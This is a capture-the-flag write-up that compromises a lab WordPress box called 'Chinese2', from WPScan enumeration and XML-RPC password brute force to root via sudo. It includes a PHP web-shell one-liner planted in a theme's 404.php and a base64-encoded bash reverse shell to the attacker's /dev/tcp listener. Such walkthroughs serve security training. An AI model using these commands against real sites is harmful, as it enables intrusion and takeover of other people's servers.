# Chinese2 — CTF Writeup

- **Target:** `172.20.10.2` (self-reports hostname `chinese2`)
- **Attacker:** `172.20.10.5` (Kali Linux)
- **Difficulty:** Easy / Beginner-friendly
- **Immediate goal:** user flag → root flag

---

## 0. Preparation

The WordPress site is not configured with its real IP — all the generated
links point to the hostname `chinese2`. Add it to `/etc/hosts` so requests
do not get redirected to an unknown host:

```bash
echo "172.20.10.2 chinese2" | sudo tee -a /etc/hosts
```

Verify:

```bash
curl -sI http://chinese2/ | head -3
```

---

## 1. Reconnaissance

A quick port scan showed a web server on port 80. Fetching the root returns
a WordPress site titled **"Chinese2"** — "Just another WordPress site".

```bash
nmap -p- --min-rate 5000 172.20.10.2
curl -s http://chinese2/ | grep -i generator
# → <meta name="generator" content="WordPress 4.9.18" />
```

`robots.txt`, `readme.html` and `xmlrpc.php` are all reachable.

---

## 2. Enumeration with WPScan

Run WPScan with aggressive detection for themes / plugins:

```bash
wpscan --url http://172.20.10.2 \
       --enumerate ap,at \
       --api-token <WPScan API token>
```

Key findings:

| Finding | Value |
|---|---|
| WordPress version | **4.9.18** (74 known vulnerabilities) |
| XML-RPC | **Enabled** (`/xmlrpc.php`) |
| Uploads directory | **Listing enabled** (`/wp-content/uploads/`) |
| `robots.txt` | exposes `/wp-admin/`, `/wp-admin/admin-ajax.php` |
| Plugins | none found (passive) |
| Themes | `twentyfifteen`, `twentyseventeen`, `twentysixteen` |

Because **XML-RPC is enabled**, we have a fast password brute-force channel
(one HTTP request can test multiple credentials via `system.multicall`).

---

## 3. User enumeration

The WordPress REST API (available since 4.7) exposes users:

```bash
curl -s http://chinese2/wp-json/wp/v2/users | jq '.[].name'
# → "123456"
```

We have exactly one user, **`123456`** (ID 1) — clearly the administrator.
The same username also appears via the author archives:

```bash
curl -s -L "http://chinese2/?author=1" | grep -o 'author-[a-z0-9]*'
# → author-123456
```

---

## 4. Password brute force over XML-RPC

Since the username is a numeric string, guess the password first with a
short wordlist, then let WPScan continue with `rockyou`:

```bash
wpscan --url http://chinese2 \
       --usernames 123456 \
       --passwords /usr/share/wordlists/rockyou.txt \
       --password-attack xmlrpc \
       --max-threads 50
```

Almost immediately:

```
[SUCCESS] - 123456 / 123456
[!] Valid Combinations Found:
    | Username: 123456, Password: 123456
```

**Credentials: `123456 : 123456`.**

Log in at `http://chinese2/wp-admin/`.

> 📸 **SCREENSHOT 1 — `screenshots/01-wp-admin-logged-in.png`**
>
> Front page after a successful login: the top WordPress admin bar is
> visible with `Howdy, 123456` — confirming admin access.

![alt text](image.png)

---

## 5. RCE through the Theme Editor

WordPress admins can edit theme files directly from the dashboard.
Open:

```
Appearance → Theme Editor → Twenty Seventeen → 404.php
```

> 📸 **SCREENSHOT 2 — `screenshots/02-theme-editor-empty.png`**
![alt text](image-1.png)

Insert a minimal web shell just after `<?php`:

```php
<?php
if(isset($_GET['c'])){ system($_GET['c']); exit; }
```

Click **Update File**.

![alt text](image-2.png)
>
> The one-liner is in place and the file has been updated successfully.

![Theme editor — after edit](screenshots/03-theme-editor-shell.png)

Sanity-check the shell:

```bash
curl -s "http://chinese2/wp-content/themes/twentyseventeen/404.php?c=id"
# → uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

We now have command execution as `www-data`.

---

## 6. Reverse shell (base64) & TTY upgrade

To make life easier, spawn a reverse shell. Base64-encode the payload so
special characters survive the URL round-trip:

```bash
# On Kali (Terminal 1)
rlwrap nc -lvnp 4444

# On Kali (Terminal 2)
B64=$(printf '%s' 'bash -i >& /dev/tcp/172.20.10.5/4444 0>&1' | base64 -w0)
CMD="echo $B64 | base64 -d | bash"
curl -sG "http://chinese2/wp-content/themes/twentyseventeen/404.php" \
     --data-urlencode "c=$CMD"
```

Now upgrade the dumb shell to a fully interactive PTY:

```bash
# inside the shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
# Ctrl+Z  (back to local terminal)
stty raw -echo; fg
# Enter
export TERM=xterm
```

Now `nano`, arrows, history, tab-completion all work.

---

## 7. User flag

`/var/www/html` (the WordPress root) — the file `user.txt` is world-readable:

```bash
cd /var/www/html
cat user.txt
```

Output:

```
flag{Great job, you've reached the user stage! Now escalate to root.}
Hint: The key is the first lowercase letter, both for name and secret.
```

The hint reads: *"the key is the first lowercase letter, both for name and
secret."* — i.e. a **single lowercase letter that is the first character
of both the username and the password.**

Take a look at `/etc/passwd`:

```bash
grep -vE 'nologin|false' /etc/passwd
```

There is only one regular user with a login shell:

```
a:x:1000:1000:a,,,:/home/a:/bin/bash
```

So the username is **`a`** and its password, following the same hint, is
**`a`** too.

```bash
su a
# Password: a
```

Shell prompt changes to `a@chinese2:/tmp$`.

---

## 8. Privilege escalation

Check the sudo rights of `a`:

```bash
sudo -l
```

Output:

```
User a may run the following commands on chinese2:
    (ALL : ALL) ALL
```

Full sudo rights — no tricks needed:

```bash
sudo su
# password: a
```

Prompt becomes `root@chinese2:~#`.

---

## 9. Root flag

```bash
cat /root/root.txt
```

```
flag{Congratulations, you have rooted this box!}
```

---

## Summary

| Stage | Technique |
|---|---|
| Recon | WordPress 4.9.18 on port 80, `/etc/hosts` for hostname `chinese2` |
| Enumeration | WPScan → XML-RPC enabled; REST API → user `123456` |
| Foothold (web) | XML-RPC brute force → `123456 : 123456` → wp-admin |
| Code execution | Theme Editor → PHP one-liner in `404.php` |
| Reverse shell | Base64-encoded `bash` → `/dev/tcp`, then PTY upgrade |
| User flag | `/var/www/html/user.txt` |
| User password | Hint → single lowercase letter, username `a`, password `a` |
| Root | `sudo -l` → `(ALL : ALL) ALL` → `sudo su` |
| Root flag | `/root/root.txt` |

### Flags

```
user: flag{Great job, you've reached the user stage! Now escalate to root.}
root: flag{Congratulations, you have rooted this box!}
```

### Key takeaways

- Always check `/etc/hosts` when WordPress links redirect to a hostname.
- WordPress REST API enumerates users even without a plugin.
- XML-RPC + `system.multicall` makes bruting ~1000× faster than `wp-login.php`.
- **Admin of a WordPress site is code execution** — theme/plugin editor is a
  direct way to get a PHP shell without uploading anything.
- Weak passwords break a "hard" service in seconds (here: `123456:123456`).
- CTF hints in files are usually literal: "the first lowercase letter" →
  the user `a` with password `a`.
